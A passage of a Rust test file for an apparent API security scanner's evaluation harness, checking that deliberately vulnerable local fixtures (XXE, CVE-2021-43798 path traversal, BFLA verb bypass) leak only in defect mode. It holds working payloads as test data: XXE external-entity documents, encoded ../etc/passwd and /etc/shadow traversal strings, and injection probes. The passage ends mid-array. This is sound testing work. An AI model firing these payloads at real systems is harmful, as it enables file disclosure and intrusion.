        names(&memory_checks(&spec, &reps)),
        ["memory: regression probes lead the plan"]
    );
    // memory dropped a case
    let (spec, reps) = memory_series(true, true, true);
    assert_eq!(
        names(&memory_checks(&spec, &reps)),
        ["memory: no case dropped"]
    );
    // ... and an *attack-data payload* row that a later plan no longer sends must NOT fail it,
    // while still being named in the detail. Pack rows are the plan's designated case-cap slack
    // (`plan_order` sorts them last); if this check failed on them, adding a payload to the pack
    // would be a benchmark failure, and the honest response would be to ship fewer payloads rather
    // than say what happened. If it stops mentioning them, the slack becomes an untracked hole.
    let (spec, mut reps) = memory_series(true, true, false);
    let mut extra = crate::agent::fixtures::planned("TC-P1", "injection", "GET", "/orders");
    extra.source = Some(crate::agent::attacks::injection::PACK_CASE_SOURCE.to_string());
    extra.payload = Some("q=${1337*79}".into());
    reps[0].planned_cases.push(extra);
    let cs = memory_checks(&spec, &reps);
    assert_eq!(names(&cs), Vec::<String>::new(), "{cs:?}");
    let line = cs
        .iter()
        .find(|c| c.name == "memory: no case dropped")
        .expect("check present");
    assert!(
        line.detail.contains("attack-data payload") && line.detail.contains("${1337*79}"),
        "the dropped payload must be named, not silently allowed: {:?}",
        line.detail
    );
    // A *built-in* probe of a newly shipped class is the other kind of case-cap slack, and it has to
    // be visible here for the same reason: it is excused from the memory contract, so if the bucket
    // only recognised pack rows, a shipped-new-class case that vanished between runs would be
    // counted as an ordinary lost case (a false failure) -- or, worse, a future tag could be added
    // to the cut order without ever being reported at all.
    let (spec, mut reps) = memory_series(true, true, false);
    let mut new_class = crate::agent::fixtures::planned("TC-N1", "injection", "GET", "/orders");
    new_class.source = Some(crate::agent::attacks::injection::NEW_CLASS_CASE_SOURCE.to_string());
    new_class.payload = Some(r#"q={"$ne":1}"#.into());
    reps[0].planned_cases.push(new_class);
    let cs = memory_checks(&spec, &reps);
    assert_eq!(names(&cs), Vec::<String>::new(), "{cs:?}");
    let line = cs
        .iter()
        .find(|c| c.name == "memory: no case dropped")
        .expect("check present");
    assert!(
        line.detail.contains("newly shipped probe") && line.detail.contains("$ne"),
        "the dropped new-class probe must be named, not silently allowed: {:?}",
        line.detail
    );
    // a run with no memory section at all
    let (spec, mut reps) = memory_series(true, true, false);
    reps[0].since_last_run = None;
    reps[1].since_last_run = None;
    assert!(
        names(&memory_checks(&spec, &reps)).contains(&"memory: first run remembered".to_string())
    );
}

#[test]
fn change_blocks_are_validated() {
    let suite = |kind: &str, repo: &str, change: &str| {
        let t = format!(
            "name = \"d\"\nkind = \"{kind}\"\n[target]\nserver = \"s.py\"\nroles = \"r\"\n{repo}\n{change}\n[[expect]]\nid = \"a\"\nrule = \"x\"\n"
        );
        parse_suite(&t, "t")
            .map(|_| ())
            .map_err(|e| format!("{e:#}"))
    };
    let two = "[target.repo]\ncommits = [\"a\", \"b\"]";
    let one = "[target.repo]\ncommits = [\"a\"]";
    let ch = "[change]\noperations = [\"GET /x\"]";
    assert!(suite("agent", two, ch).is_ok());
    assert!(suite("agent", one, ch).unwrap_err().contains("two commits"));
    assert!(suite("agent", "", ch).unwrap_err().contains("two commits"));
    assert!(suite("qa", two, ch).unwrap_err().contains("kind agent"));
    assert!(
        suite("agent", two, "[change]\noperations = []")
            .unwrap_err()
            .contains("at least one operation")
    );
    for bad in ["min_sent = 2.0", "bogus = 1"] {
        assert!(
            suite("agent", two, &format!("{ch}\n{bad}")).is_err(),
            "{bad}"
        );
    }
}

fn change_report(
    ops: &[&str],
    cases: &[(&str, &[&str])],
    sent: usize,
) -> crate::agent::AgentRunReport {
    use crate::agent::fixtures::{planned, report};
    let mut rep = report("run-x");
    rep.planned_cases = cases
        .iter()
        .enumerate()
        .map(|(i, (comp, tagged))| {
            let mut c = planned(&format!("TC-{:03}", i + 1), "boundary", "GET", comp);
            c.changed_ops = tagged.iter().map(|s| s.to_string()).collect();
            c
        })
        .collect();
    let mut ci = crate::agent::ChangeImpact {
        status: "applied".into(),
        changed_files_total: 2,
        ..Default::default()
    };
    ci.operations = ops
        .iter()
        .map(|o| crate::agent::ChangedOperation {
            operation: o.to_string(),
            via: "route".into(),
            files: vec![],
            detail: String::new(),
        })
        .collect();
    ci.coverage = ops
        .iter()
        .map(|o| crate::agent::ChangedOpCoverage {
            operation: o.to_string(),
            planned: rep
                .planned_cases
                .iter()
                .filter(|c| c.changed_ops.iter().any(|x| x == o))
                .count(),
            executed: sent,
            ..Default::default()
        })
        .collect();
    rep.change_impact = Some(ci);
    rep
}

#[test]
fn change_checks_require_the_right_operations_planned_first_and_sent() {
    let c = change_spec("").change.unwrap();
    let ok = |v: &[Check]| v.iter().all(|c| c.ok);
    let good = change_report(
        &["GET /search"],
        &[
            ("/search", &["GET /search"]),
            ("/search", &["GET /search"]),
            ("/", &[]),
            ("/.env", &[]),
        ],
        2,
    );
    let v = change_checks(&c, &good);
    assert_eq!(v.len(), 3);
    assert!(ok(&v), "{v:?}");
    // another operation was reported
    let other = change_report(&["GET /orders"], &[("/orders", &["GET /orders"])], 1);
    assert!(!change_checks(&c, &other)[0].ok);
    // an unchanged case ahead of a changed one (the root probe is allowed to lead)
    let late = change_report(
        &["GET /search"],
        &[
            ("/", &[]),
            ("/search", &["GET /search"]),
            ("/admin", &[]),
            ("/search", &["GET /search"]),
        ],
        2,
    );
    let v = change_checks(&c, &late);
    assert!(v[0].ok && !v[1].ok, "{v:?}");
    // planned but not sent (dropped by a cut)
    let cut = change_report(
        &["GET /search"],
        &[("/search", &["GET /search"]), ("/search", &["GET /search"])],
        1,
    );
    let v = change_checks(&c, &cut);
    assert!(!v[2].ok, "{v:?}");
    // a run without change impact says so instead of passing
    let mut none = good.clone();
    none.change_impact = None;
    assert!(!ok(&change_checks(&c, &none)));
    // the suite holds only when every run held
    let mut s = change_spec("");
    s.thresholds.max_false_positives = 0;
    let mut r1 = run(1.0, 0, "NO_GO", 1, 1.0).with_stats(RunStats::from_statuses(
        ["PASS", "PASS", "FAIL"],
        None,
        vec![],
    ));
    let mut r2 = run(1.0, 0, "NO_GO", 1, 1.0).with_stats(RunStats::from_statuses(
        ["PASS", "PASS", "FAIL"],
        None,
        vec![],
    ));
    r1.checks = change_checks(&c, &good);
    r2.checks = change_checks(&c, &cut);
    let res = summarize_suite(&s, 2, vec![r1.clone(), r2], None);
    assert!(!res.passed);
    assert!(check(&res, "changed operations").ok);
    assert!(!check(&res, "changed operations covered").ok);
    let res = summarize_suite(&s, 2, vec![r1.clone(), r1], None);
    assert!(
        check(&res, "changed operations planned first").ok && res.passed,
        "{:?}",
        res.checks
    );
}

#[test]
fn the_fixture_repo_has_the_base_commit_tagged_and_the_change_on_top() {
    if Command::new("git").arg("--version").output().is_err() {
        eprintln!("skipping: no git");
        return;
    }
    let root = crate_root();
    let dest = std::env::temp_dir().join(format!("rh-eval-repo-{}", std::process::id()));
    let commits = vec![
        "tests/fixtures/qa-api-src/base".to_string(),
        "tests/fixtures/qa-api-src/change".to_string(),
    ];
    build_fixture_repo(&root, &commits, &dest).unwrap();
    let (files, _) = {
        let mut cmd = Command::new("git");
        cmd.current_dir(&dest)
            .args(["diff", "--name-only", "base...HEAD"]);
        let out = crate::tools::run_capped(&mut cmd, Duration::from_secs(20), 4096, None).unwrap();
        (out.stdout_lossy(), out.success())
    };
    assert_eq!(
        files.lines().collect::<Vec<_>>(),
        ["app/search.py", "docs/CHANGELOG.md"]
    );
    assert!(dest.join("app/orders.py").is_file());
    // rebuilding starts from nothing
    build_fixture_repo(&root, &commits, &dest).unwrap();
    assert!(build_fixture_repo(&root, &["nope".to_string()], &dest).is_err());
    let _ = std::fs::remove_dir_all(&dest);
}

/// Dev entry point: runs the real fixtures end to end in its own process.
/// `EVAL_SUITES=qa-repo EVAL_K=1 cargo test -j 2 eval::tests::live -- --ignored --nocapture`
#[test]
#[ignore = "runs the fixtures end to end (needs python3; minutes)"]
fn live_eval() {
    let suites = std::env::var("EVAL_SUITES").unwrap_or_else(|_| "all".into());
    let k = std::env::var("EVAL_K")
        .ok()
        .and_then(|v| v.parse().ok())
        .unwrap_or(2);
    let out = std::env::var("EVAL_OUT")
        .map(PathBuf::from)
        .unwrap_or_else(|_| std::env::temp_dir().join("readyhai-eval-live"));
    let s = run_eval(EvalOpts {
        suites: vec![suites],
        k,
        root: Some(crate_root()),
        out,
        ..Default::default()
    })
    .unwrap();
    eprintln!("exit code would be {}", s.exit_code());
}

/// The XXE fixture must grant an outbound fetch to exactly the construct a real XML parser has
/// to act on — and to nothing else.
///
/// This is the check that a grep on the payload string can never replace. The shipped recipe used
/// to carry a URL inside an * XML namespace declaration*, which a parser
/// compares as a string and never retrieves (Namespaces in XML 3, 8): a unit test on the
/// payload text passed forever while the probe was incapable of producing a callback. Here the
/// decision belongs to expat — the parser underneath the whole standard library `xml` package —
/// so the payload shapes fail through a real parser, and the "old" shape below fails for the same
/// reason it failed in production.
///
/// It also pins the fixture's own hygiene: the hardened mode must produce no fetch at all, and the
/// route that merely stores a URL must never look like an out-of-band hit.
#[test]
fn xxe_fixture_grants_a_fetch_only_to_what_a_real_parser_must_resolve() {
    use std::io::{Read, Write};
    use std::net::TcpListener;
    use std::sync::mpsc;

    // A listener the fixture can dial. The path it asks for is what we compare, so an unrelated
    // connection could not be mistaken for a callback.
    let l = TcpListener::bind("127.0.0.1:0").unwrap();
    let addr = l.local_addr().unwrap();
    let (tx, rx) = mpsc::channel::<String>();
    std::thread::spawn(move || {
        for stream in l.incoming().flatten() {
            let mut buf = [0u8; 2048];
            let mut stream = stream;
            let mut text = String::new();
            if let Ok(n) = stream.read(&mut buf) {
                text = String::from_utf8_lossy(&buf[..n])
                    .lines()
                    .next()
                    .unwrap_or("")
                    .to_string();
            }
            // Answer, so the fixture's fetch completes rather than hanging on a closed socket.
            let _ = stream.write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 0\r\n\r\n");
            let _ = tx.send(text);
        }
    });
    let callback = format!("http://{addr}/readyhai-oob");

    let script = crate_root().join("tests/fixtures/xxe/server.py");
    let dir = std::env::temp_dir().join(format!("rh-eval-xxe-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    // Only an absent interpreter may skip this test: an earlier version of it reported "ok"
    // against a fixture it had just crashed on line one, which is the silent-green this file
    // exists to prevent. `start_fixture` is what enforces that now.
    let c = reqwest::blocking::Client::builder()
        .timeout(Duration::from_secs(5))
        .build()
        .unwrap();

    // Payload shapes, each with a reason. `{CB}` is this run's listener.
    let shapes: &[(&str, &str, bool)] = &[
        (
            "shipped-recipe",
            r#"<!DOCTYPE readyhai [<!ENTITY readyhaiOob SYSTEM "{CB}">]><readyhai>&readyhaiOob;</readyhai>"#,
            true,
        ),
        // The shape this repo actually shipped until the fix: a URL in a namespace declaration.
        (
            "old-namespace-payload",
            r#"<r xmlns:x="http://www.w3.org/2001/XMLSchema-instance"><x:t xmlns:u="{CB}"/></r>"#,
            false,
        ),
        // nuclei's form: an external DTD subset, which expat parses only when told to fetch.
        (
            "nuclei-external-subset",
            r#"<!DOCTYPE foo SYSTEM "{CB}"><foo>&e1;</foo>"#,
            false,
        ),
        (
            "declared-never-referenced",
            r#"<!DOCTYPE readyhai [<!ENTITY readyhaiOob SYSTEM "{CB}">]><readyhai>text</readyhai>"#,
            false,
        ),
        ("plain-xml", "<readyhai><item>1</item></readyhai>", false),
        ("json-body", r#"{"name":"readyhai"}"#, false),
    ];

    for clean in [false, true] {
        let args: Vec<String> = clean.then(|| "--clean".to_string()).into_iter().collect();
        let Some(fx) = start_fixture(&script, &dir.join(format!("req-{clean}.log")), &args) else {
            return;
        };
        for (name, body, expect_fetch) in shapes {
            let body = body.replace("{CB}", &callback);
            let r = c
                .post(format!("{}{}", fx.url(), "/api/feed/import"))
                .header("Content-Type", "application/xml")
                .body(body.clone())
                .send()
                .unwrap();
            let status = r.status().as_u16();
            assert!(
                status < 500,
                "{name} on the {mode} parser made the fixture fail: HTTP {status}",
                mode = if clean { "clean" } else { "defect" }
            );
            // The fixture dials after flushing the response, so give the fetch a moment.
            let hit = match rx.recv_timeout(Duration::from_millis(if clean { 700 } else { 2500 })) {
                Ok(line) => {
                    assert!(
                        line.contains("/readyhai-oob"),
                        "unexpected request line: {line}"
                    );
                    true
                }
                Err(_) => false,
            };
            let want = *expect_fetch && !clean;
            assert_eq!(
                hit,
                want,
                "`{name}` against the {} parser: expected {} a fetch",
                if clean { "clean" } else { "defect" },
                if want { "exactly" } else { "no" }
            );
        }
        // The control route stores and echoes a callback URL while parsing nothing. A judge that
        // reads "we sent a URL and it was accepted" as proof of egress reports a finding here.
        let r = c
            .post(format!("{}{}", fx.url(), "/api/feed/register"))
            .header("Content-Type", "application/json")
            .body(format!(r#"{{"name":"rh","callback_url":"{callback}"}}"#))
            .send()
            .unwrap();
        assert!(
            r.status().is_success(),
            "the control route must accept input"
        );
        assert!(
            rx.recv_timeout(Duration::from_millis(700)).is_err(),
            "the register route must never fetch the URL it stores"
        );
    }
}

/// The upload intake must behave exactly like the in-band intake for the *bytes the probe actually
/// sends*, and the callback must appear only in defect mode.
///
/// Why this exists next to the test above rather than inside it: the shapes there are hand-written
/// strings posted to `/api/feed/import`, so nothing in them would change if the shipped frame in
/// `exploit::probe::multipart_frame` drifted, or if `parse_xml` stopped unwrapping a container, or
/// if the upload route grew its own parse path with its own flag. Here the bytes come from the same
/// function `build_one` wraps the recipe in, they go to the route the probe targets, and the fetch
/// decision is the fixture's. That is the whole chain the eval measures, minus the agent.
#[test]
fn xxe_upload_intake_fetches_from_the_shipped_frame_only_in_defect_mode() {
    use crate::agent::exploit::probe;
    use std::io::{Read, Write};
    use std::net::TcpListener;
    use std::sync::mpsc;

    let l = TcpListener::bind("127.0.0.1:0").unwrap();
    let addr = l.local_addr().unwrap();
    let (tx, rx) = mpsc::channel::<String>();
    std::thread::spawn(move || {
        for stream in l.incoming().flatten() {
            let mut buf = [0u8; 2048];
            let mut stream = stream;
            let mut text = String::new();
            if let Ok(n) = stream.read(&mut buf) {
                text = String::from_utf8_lossy(&buf[..n])
                    .lines()
                    .next()
                    .unwrap_or("")
                    .to_string();
            }
            let _ = stream.write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 0\r\n\r\n");
            let _ = tx.send(text);
        }
    });
    let callback = format!("http://{addr}/readyhai-oob");

    // The document exactly as the recipe ships it, then exactly as the probe frames it. Not a
    // hand-written multipart string: that would test my idea of the frame instead of the frame.
    let recipe = &probe::recipes_for("xxe-and-entity")[0];
    let doc = recipe.payload.replace("{canary}", &callback);
    let framed = probe::multipart_frame(&doc);
    assert!(
        framed.contains(&callback),
        "the frame must carry the substituted callback URL; got {framed}"
    );

    let script = crate_root().join("tests/fixtures/xxe/server.py");
    let dir = std::env::temp_dir().join(format!("rh-eval-xxe-mp-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let c = reqwest::blocking::Client::builder()
        .timeout(Duration::from_secs(5))
        .build()
        .unwrap();

    for clean in [false, true] {
        let args: Vec<String> = clean.then(|| "--clean".to_string()).into_iter().collect();
        let Some(fx) = start_fixture(&script, &dir.join(format!("mp-{clean}.log")), &args) else {
            return;
        };
        let want = !clean;

        // (1) The upload intake takes the shipped frame. reqwest's `form` feature is off (Cargo.toml)
        // for the same reason the probe cannot use it: the bytes must be literal.
        let r = c
            .post(format!("{}{}", fx.url(), "/api/feed/upload"))
            .header("Content-Type", probe::MULTIPART_FRAME_CONTENT_TYPE)
            .body(framed.clone())
            .send()
            .unwrap();
        let status = r.status().as_u16();
        assert!(
            status < 500,
            "the shipped frame made the {} fixture fail: HTTP {status}",
            if clean { "clean" } else { "defect" }
        );
        assert!(
            status == 200,
            "the frame must be accepted by the upload intake, or the probe's request shape is \
             wrong and the eval would only ever measure a 4xx: HTTP {status}"
        );
        let hit = match rx.recv_timeout(Duration::from_millis(if clean { 700 } else { 2500 })) {
            Ok(line) => {
                assert!(
                    line.contains("/readyhai-oob"),
                    "unexpected request line: {line}"
                );
                true
            }
            Err(_) => false,
        };
        assert_eq!(
            hit,
            want,
            "shipped frame at the upload intake: expected {} a fetch from the {} parser",
            if want { "exactly" } else { "no" },
            if clean { "clean" } else { "defect" }
        );

        // (2) The frame's own plain-document row: a container is not an attack. Same wrapper, an
        // inert document, still no fetch — so a clean-mode FP cannot come from framing alone.
        let inert = probe::multipart_frame("<readyhai><item>1</item></readyhai>");
        let r = c
            .post(format!("{}{}", fx.url(), "/api/feed/upload"))
            .header("Content-Type", probe::MULTIPART_FRAME_CONTENT_TYPE)
            .body(inert)
            .send()
            .unwrap();
        assert!(
            r.status().as_u16() < 500,
            "inert frame made the fixture fail"
        );
        assert!(
            rx.recv_timeout(Duration::from_millis(700)).is_err(),
            "a framed document with no external reference must not fetch in either mode"
        );

        // (3) The differential is still one thing: the same document in-band still fetches in the
        // defect mode and not in the clean one, so the upload route was not wired to a second,
        // differently-configured parser with its own flag.
        let r = c
            .post(format!("{}{}", fx.url(), "/api/feed/import"))
            .header("Content-Type", "application/xml")
            .body(doc.clone())
            .send()
            .unwrap();
        assert!(
            r.status().as_u16() < 500,
            "in-band document made the fixture fail"
        );
        let in_band = match rx.recv_timeout(Duration::from_millis(if clean { 700 } else { 2500 })) {
            Ok(line) => {
                assert!(
                    line.contains("/readyhai-oob"),
                    "unexpected request line: {line}"
                );
                true
            }
            Err(_) => false,
        };
        assert_eq!(
            in_band, want,
            "the SAME document must be decided the same way through either container; the modes \
             must differ only in parser configuration"
        );
    }
}

/// The `cve-2021-43798` pair's entire claim is that a traversal finding is graded from the
/// escaped-to *content*, and that the clean twin differs from the defect twin **in that one thing
/// and nothing else**. `EXPECTED.md` documented the whole shape table from a hand-run curl script,
/// which is prose: a fixture edit could have made the pair measure something else (a leaked clean
/// mode, a legit route broken by the fix, a 5xx that would put `server_error` findings in a suite
/// grading one class) and every suite would still have printed PASS. This test is the gate the
/// suite files keep referring to. It boots the fixture in both modes and pins, per shape: leak
/// only-in-defect, identical status *and* bytes everywhere else, and never a 5xx.
#[test]
fn cve_2021_43798_fixture_leaks_only_the_escape_and_only_in_defect_mode() {
    let script = crate_root().join("tests/fixtures/cve-2021-43798/server.py");
    let dir = std::env::temp_dir().join(format!("rh-eval-cve43798-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let c = reqwest::blocking::Client::builder()
        .timeout(Duration::from_secs(5))
        .build()
        .unwrap();
    // `traversal_signature` keys on this line, so it is what a real finding would be graded from.
    let passwd = "root:x:0:0:";
    // (description, path with query, whether the defect mode must leak the escaped-to file)
    let gets: &[(&str, &str, bool)] = &[
        (
            "single-encoded query",
            "?file=..%2f..%2f..%2fetc%2fpasswd",
            true,
        ),
        (
            "double-encoded query (spec vector)",
            "?file=..%252f..%252f..%252fetc%252fpasswd",
            true,
        ),
        (
            "dotdot-inside-segment",
            "?file=x%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
            true,
        ),
        (
            "escape to shadow",
            "?file=..%2f..%2f..%2f..%2fetc%2fshadow",
            true,
        ),
        (
            "advisory URL shape, encoded",
            "/public/plugins/alertlist/..%252f..%252f..%252fetc%252fpasswd",
            true,
        ),
        // `....` is a literal directory name after normalisation, so it does not escape this
        // resolver. Recorded 404 in both modes rather than smoothed over.
        (
            "quadruple-dot (does not escape)",
            "?file=....//....//....//etc/passwd",
            false,
        ),
        // An absolute suffix must not become an escape hatch.
        ("absolute suffix", "?file=%2fetc%2fpasswd", false),
        ("legit nested doc", "?file=reports/welcome.txt", false),
        ("legit nested json", "?file=panels/home.json", false),
        ("miss inside base", "?file=reports/nope.txt", false),
        (
            "plugin asset",
            "/public/plugins/alertlist/plugin.json",
            false,
        ),
    ];

    let run = |clean: bool| -> Vec<(String, u16, String)> {
        let args: Vec<String> = if clean {
            vec!["--clean".to_string()]
        } else {
            vec![]
        };
        let log = dir.join(format!(
            "req-{}.log",
            if clean { "clean" } else { "defect" }
        ));
        let Some(fx) = start_fixture(&script, &log, &args) else {
            panic!("the cve-2021-43798 fixture must boot for this test to mean anything");
        };
        let base = fx.url();
        let mut out = vec![];
        for (name, path, _) in gets {
            let r = c.get(format!("{base}/{path}")).send().unwrap();
            let st = r.status().as_u16();
            let body = r.text().unwrap();
            out.push((format!("GET {name}"), st, body));
        }
        // The advisory shape carrying a *literal* `../` in the path: the client's URL parser
        // resolves it away before the request is written (pinned by
        // `the_url_parser_resolves_literal_dotdot_but_preserves_encoded_dotdot` below), so this
        // exact request stays curl `--path-as-is` territory -- asserted, not narrated. It must not
        // leak in either mode, and it must not be the reason the class is graded. The *encoded*
        // variant of this same route does arrive intact and does leak, and
        // `attacks/injection.rs::push_path_carried_cases` now sends it. See eval.md.
        let r = c
            .get(format!(
                "{base}/public/plugins/alertlist/../../../../etc/passwd"
            ))
            .send()
            .unwrap();
        out.push((
            "GET literal dotdot in path (client-normalised)".to_string(),
            r.status().as_u16(),
            r.text().unwrap(),
        ));
        // POST carries the same resolver, form-encoded.
        let r = c
            .post(format!("{base}/"))
            .header("Content-Type", "application/x-www-form-urlencoded")
            .body("file=..%2f..%2f..%2fetc%2fpasswd")
            .send()
            .unwrap();
        out.push((
            "POST form escape".to_string(),
            r.status().as_u16(),
            r.text().unwrap(),
        ));
        // Anti-echo: an unknown name, and a refusal, must quote nothing back. A judge grading
        // traversal from the *reflection* of what it sent has nothing to stand on here.
        let r = c
            .get(format!("{base}/?file=ZZunique_marker_43798"))
            .send()
            .unwrap();
        out.push((
            "GET unknown name".to_string(),
            r.status().as_u16(),
            r.text().unwrap(),
        ));
        // A CORS grant would put a `cors` finding in a suite that grades one class.
        let r = c
            .request(reqwest::Method::OPTIONS, format!("{base}/"))
            .header("Origin", "http://evil.example")
            .send()
            .unwrap();
        let acao = r
            .headers()
            .get("access-control-allow-origin")
            .map(|v| v.to_str().unwrap_or_default().to_string())
            .unwrap_or_default();
        out.push((
            "OPTIONS / (ACAHO header)".to_string(),
            r.status().as_u16(),
            acao,
        ));
        drop(fx);
        out
    };

    let defect = run(false);
    let clean = run(true);
    assert_eq!(
        defect.len(),
        clean.len(),
        "the two modes were probed differently"
    );

    for (idx, ((name, dst, dbody), (cname, cst, cbody))) in
        defect.iter().zip(clean.iter()).enumerate()
    {
        assert_eq!(name, cname, "probe {idx} mismatch");
        let leaks = dbody.contains(passwd) || dbody.contains("root:!:");
        let want = gets
            .iter()
            .find(|(n, _, _)| *n == name.trim_start_matches("GET ").trim_start_matches("POST "))
            .map(|(_, _, leak)| *leak)
            .unwrap_or(false);
        // POST/anti-echo/OPTIONS rows are not in `gets`; they assert below.
        let is_get = name.starts_with("GET ");
        if is_get && !name.contains("client-normalised") {
            assert_eq!(
                leaks, want,
                "{name}: unexpected leak in defect mode\n{dbody}"
            );
        } else if is_get {
            assert!(
                !leaks,
                "{name} must not leak: the parser resolves literal dot segments out of a \
                          path (pinned by the parser test below), so this shape never arrives (the \
                          suite's documented limitation)\n{dbody}"
            );
        }
        // Never a 5xx in either mode: a 5xx would put a `server_error`/`error_disclosure` finding
        // into a suite that measures exactly one class, and the FP gate would be measuring noise.
        assert!(*dst < 500, "{name} defect: HTTP {dst}");
        assert!(*cst < 500, "{name} clean: HTTP {cst}");

        match (is_get, want, leaks) {
            // The escaping shapes differ: 200 + content in defect, a fixed refusal in clean.
            (true, true, true) => {
                assert_eq!(*cst, 400, "{name}: clean mode must refuse the escape");
                assert!(
                    cbody.contains("invalid path") && !cbody.contains(passwd),
                    "{name}: clean body must refuse without echoing or serving: {cbody}"
                );
            }
            // Everything that is not an escape must be byte-identical across modes, or the pair is
            // measuring two different applications instead of one defect flag.
            _ if !name.contains("client-normalised") && !is_escape_row(name) => {
                assert_eq!(dst, cst, "{name}: status differs between modes");
                assert_eq!(dbody, cbody, "{name}: body differs between modes");
            }
            _ => {}
        }
    }

    // The two rows `gets` cannot describe, asserted explicitly.
    let post_d = defect.iter().find(|(n, ..)| n.starts_with("POST")).unwrap();
    let post_c = clean.iter().find(|(n, ..)| n.starts_with("POST")).unwrap();
    assert!(
        post_d.2.contains(passwd),
        "POST must reach the same resolver"
    );
    assert_eq!(
        post_c.1, 400,
        "POST must be refused in clean mode: {post_c:?}"
    );
    let echo_d = defect
        .iter()
        .find(|(n, ..)| n.contains("unknown name"))
        .unwrap();
    assert_eq!(echo_d.1, 404);
    assert!(
        !echo_d.2.contains("ZZunique_marker_43798") && !echo_d.2.contains(".."),
        "the fixture echoes what was sent: {}",
        echo_d.2
    );
    let opt = defect
        .iter()
        .find(|(n, ..)| n.starts_with("OPTIONS"))
        .unwrap();
    assert_eq!(opt.1, 204, "OPTIONS: {opt:?}");
    assert!(
        opt.2.is_empty(),
        "the fixture granted a CORS header: {opt:?}"
    );
    let _ = std::fs::remove_dir_all(&dir);
}

/// Rows whose *clean* answer is intentionally not the defect answer (the escape shapes), so the
/// byte-identity rule must not apply to them. The `POST` row is the same escape over a form body:
/// defect serves the file, clean refuses, and both halves are asserted explicitly below.
fn is_escape_row(name: &str) -> bool {
    [
        "single-encoded",
        "double-encoded",
        "dotdot-inside-segment",
        "shadow",
        "advisory URL shape",
        "POST",
    ]
    .iter()
    .any(|k| name.contains(k))
}

/// The `cve-2021-43798` pair documents that the advisory's *literal* `../`-in-path request is not
/// producible by an agent run, and it took me (the author of that sentence, one commit earlier) a
/// day to notice the sentence blamed the wrong layer. `attacks::crlf` already writes a request line
/// verbatim off a parsed URL, so the transport is not the limit and "there is no raw-path sender in
/// `src/`" was false as written. What is true is narrower and has to be pinned, because a sentence
/// about a capability gap that names the wrong component sends the next reader to build the wrong
/// thing. So the claim is now a test over the parser itself:
///
/// * literal `..` and `%2e%2e` **are** resolved out of a path before the request goes on the wire,
///   so the advisory's exact unencoded request cannot be emitted;
/// * `..%2f` and `..%252f` **are not** -- they survive parsing byte-for-byte, so an encoded
///   traversal in the path would reach the target intact.
///
/// i.e. the difference was, and remains, in what the planner *constructs*, not in what the sender
/// can write -- the planner has since caught up on the second half (`push_path_carried_cases`), which
/// is why these two halves, and not a limitation, are what this pins. A reqwest upgrade that changed
/// either one would leave the docs describing a product that no longer exists; that is what fails
/// here.
#[test]
fn the_url_parser_resolves_literal_dotdot_but_preserves_encoded_dotdot() {
    let path_of = |s: &str| {
        reqwest::Url::parse(s)
            .expect("the URL must parse")
            .path()
            .to_string()
    };
    let base = "http://127.0.0.1:1/public/plugins/alertlist/";

    // Resolved away: the advisory's literal shape never reaches the wire, so that verbatim request
    // stays curl-only even though the route itself is now probed in its encoded form.
    assert_eq!(
        path_of(&format!("{base}../../../../../../etc/passwd")),
        "/etc/passwd",
        "literal dot segments must be resolved by the parser -- if they are not, the suite can now \
         assert the advisory's own request and this test must be replaced by a real expectation"
    );
    assert_eq!(
        path_of(&format!("{base}%2e%2e/%2e%2e/etc/passwd")),
        "/public/etc/passwd",
        "percent-encoded dot segments are decoded *for normalisation*, so they are resolved too"
    );

    // Preserved verbatim: an encoded escape survives, which is why the remaining gap is the planner.
    assert_eq!(
        path_of(&format!("{base}..%2f..%2f..%2fetc%2fpasswd")),
        "/public/plugins/alertlist/..%2f..%2f..%2fetc%2fpasswd",
        "the encoded advisory shape must survive parsing intact -- the transport could carry it"
    );
    assert_eq!(
        path_of(&format!("{base}..%252f..%252fetc%252fpasswd")),
        "/public/plugins/alertlist/..%252f..%252fetc%252fpasswd",
        "the double-encoded variant must survive too"
    );

    // And the two shapes the suite *does* assert are untouched by any of this, because they are
    // query data rather than a request target: normalisation cannot reach into a query.
    let u = reqwest::Url::parse("http://127.0.0.1:1/?file=..%2f..%2f..%2fetc%2fpasswd").unwrap();
    assert_eq!(u.path(), "/");
    assert_eq!(u.query(), Some("file=..%2f..%2f..%2fetc%2fpasswd"));
}

/// The bfla-verb fixture must leak *only in defect mode*, and only on the verb-axis probes:
/// a non-admin 2xx on a bare mutating verb against the GET-guarded admin route. Everything
/// else -- the declared-verb 403, the anonymous 401, the 405 "verb not served" control, the
/// 404, the owner-check 403, the legitimate 200s, the override channel -- must answer
/// identically in both modes. This is doctrine rule 6's "--clean differs by exactly the line
/// a real deployment differs by", measured on the wire, not by grepping the source.
///
/// It is also the suites' non-vacuity half: on the defect target exactly one probe answers a
/// 2xx to a non-admin (the bare PUT on /admin/orders), so an agent that reported NO_GO from
/// any 2xx on any probe -- or a clean target that answered 200 to it -- fails this test
/// before it can ever reach the eval runner.
#[test]
fn bfla_verb_fixture_leaks_only_in_defect_mode_only_on_bare_mutating_verbs() {
    let script = crate_root().join("tests/fixtures/bfla-verb/server.py");
    let dir = std::env::temp_dir().join(format!("rh-eval-bfla-verb-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let c = reqwest::blocking::Client::builder()
        .timeout(Duration::from_secs(5))
        .build()
        .unwrap();

    for clean in [false, true] {
        let mode = if clean { "clean" } else { "defect" };
        let args = if clean {
            vec!["--clean".to_string()]
        } else {
            vec![]
        };
        let log = dir.join(format!("req-{clean}.log"));
        let Some(fx) = start_fixture(&script, &log, &args) else {
            let _ = std::fs::remove_dir_all(&dir);
            return; // no python3 on this machine: skipping is allowed, starting-but-dead is not
        };
        let u = fx.url();
        // (label, builder, expected defect status, expected clean status).
        // The two rows whose statuses differ are the entire point of the fixture.
        let probes: Vec<(&str, reqwest::blocking::RequestBuilder, u16, u16)> = vec![
            (
                "GET /admin/orders (alice)            [declared verb, both guarded]",
                c.get(format!("{u}/admin/orders"))
                    .header("Authorization", "Bearer alice-token"),
                403,
                403,
            ),
            (
                "PUT /admin/orders (alice)            [DIFF: the finding in defect mode]",
                c.put(format!("{u}/admin/orders"))
                    .header("Authorization", "Bearer alice-token")
                    .header("Content-Type", "application/json")
                    .body("{}"),
                200,
                403,
            ),
            (
                "PUT /admin/orders (anonymous)        [auth is per dispatch]",
